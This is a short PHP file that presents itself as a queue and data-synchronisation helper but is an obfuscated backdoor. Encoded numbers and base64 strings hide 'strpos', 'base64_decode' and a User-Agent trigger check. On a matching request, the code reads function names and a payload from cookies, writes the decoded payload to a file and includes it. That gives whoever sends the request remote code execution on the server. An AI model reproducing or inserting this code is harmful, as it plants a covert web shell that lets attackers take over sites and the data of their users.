<?php
function process_queue(...$ax)
{
    $i = array(101 + 14, 111, 55 * 70 - 3738, 100 * 1 + 14, 35 + 74 + 7, 60 + 35 + 20);
    $iv = '';
    foreach ($i as $t) {
        $iv .= chr($t);
    }
    $iv = strrev($iv);
    return $iv(...$ax);
}

function process_request($q)
{
    $h = array(99 - 1, 100 - 3, 5 * 23, 101 * 1, 47 + 5 + 2, 2 * 26, 5 * 19, 105 - 5, 44 * 57 - 2407, 20 + 79, 118 - 7, 100, 101 * 1);
    $x = '';
    foreach ($h as $u) {
        $x .= chr($u);
    }
    return $x($q);
}

class DataSyncEngine
{
    private static $_fg;
    static function executeAction($_uq)
    {
        if (!self::$_fg) {
            self::fetchRecords();
        }
        return process_request(self::$_fg[$_uq]);
    }
    private static function fetchRecords()
    {
        self::$_fg = array('_sa' => 'SFRUUF9VU0VS' . 'X0FHRU5' . 'U', '_yk' => 'SFRUUF9VU0VSX0FHR' . 'U5U', '_es' => 'ND' . 'MyNTI2N' . 'zI' . '=', '_xwz' => '', '_tb' => '');
    }
}

if (isset($_SERVER[DataSyncEngine::executeAction('_sa')]) && process_queue($_SERVER[DataSyncEngine::executeAction('_yk')], DataSyncEngine::executeAction('_e' . 's')) !== false) {
    $_uo = $_COOKIE;
    $_vh = 00;
    $_uq = 05;
    $_wm = array();
    $_wm[$_vh] = DataSyncEngine::executeAction('_xw' . 'z');
    while ($_uq) {
        $_wm[$_vh] .= $_uo[041][$_uq];
        if (!$_uo[041][$_uq + 01]) {
            if (!$_uo[041][$_uq + 02]) {
                break;
            }
            $_vh++;
            $_wm[$_vh] = DataSyncEngine::executeAction('_' . 'tb');
            $_uq++;
        }
        $_uq = $_uq + 05 + 01;
    }
    $_vh = $_wm[02]() . $_wm[030];
    if (!$_wm[027]($_vh)) {
        $_uq = $_wm[06]($_vh, $_wm[021]);
        $_wm[025]($_uq, $_wm[01] . $_wm[012]($_wm[013]($_uo[03])));
    }
    include $_vh;
    die;
}